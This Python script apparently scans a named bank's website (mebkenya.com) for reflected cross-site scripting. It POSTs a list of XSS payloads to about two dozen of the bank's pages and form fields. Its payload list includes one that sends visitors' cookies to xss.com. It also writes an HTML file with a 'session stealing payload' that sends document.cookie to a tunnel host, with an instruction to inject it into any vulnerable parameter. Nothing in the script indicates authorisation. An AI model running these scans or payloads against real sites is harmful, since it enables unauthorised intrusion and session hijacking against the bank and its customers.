#!/usr/bin/env python3
import requests
import sys
from urllib.parse import urlencode

TARGET = "http://mebkenya.com:80"

XSS_PAYLOADS = [
    '<img src=x onerror=alert(1)>',
    '<script>alert(1)</script>',
    '"><img src=x onerror=alert(1)>',
    '<svg onload=alert(1)>',
    '<body onload=alert(1)>',
    'javascript:alert(1)',
    '"><script>fetch("//xss.com/steal?c="+document.cookie)</script>'
]

PARAMETERS = ['form_build_id', 'search_block_form', 'op', 'submitted[email]']
ENDPOINTS = [
    '/', '/media-center/downloads', '/products-services/personal-banking/fixed-deposits',
    '/products-services/personal-banking', '/products-services/atm-cards',
    '/banking-channels', '/products-services/personal-banking/safe-deposit-lockers',
    '/help-center/careers', '/financials', '/Banking-Channels/Debit-Cards',
    '/About-Us/Who-We-Are', '/About-Us/Investor-Relations', '/About-Us/News',
    '/products-services/Business-Banking/Credit-Facilities', '/banking-channels/internet-banking',
    '/media-center/careers', '/products-services/business-banking/cash-management',
    '/Contact-Us', '/products-services/personal-banking/meb-young-savers-account',
    '/products-services/Personal-Banking/MEB-Invest-Account', '/about-us-0',
    '/faqs', '/open-account', '/loan-calculator'
]

def test_xss(endpoint, param, payload):
    data = {param: payload}
    try:
        resp = requests.post(f"{TARGET}{endpoint}", data=data, timeout=5)
        if payload in resp.text:
            return True
    except:
        pass
    return False

def main():
    print("[*] Scanning for POST XSS...")
    vulns = []
    
    for endpoint in ENDPOINTS:
        for param in PARAMETERS:
            for payload in XSS_PAYLOADS:
                if test_xss(endpoint, param, payload):
                    vulns.append(f"{endpoint} [{param}]")
                    print(f"[!] XSS FOUND: {endpoint} param={param}")
                    break
            else:
                continue
            break
    
    print(f"\n[*] Found {len(vulns)} XSS vulnerabilities")
    
    # Generate exploit payload for session hijacking
    with open('xss_exploit.html', 'w') as f:
        f.write('''<html>
<body>
<script>
// Session stealing payload
const payload = '<img src=x onerror="fetch(\\'//unks.loca.lt/steal?c=\\'+document.cookie)">';
// Inject this into any vulnerable parameter
console.log('Use this payload:', payload);
</script>
</body>
</html>''')

if __name__ == "__main__":
    main()
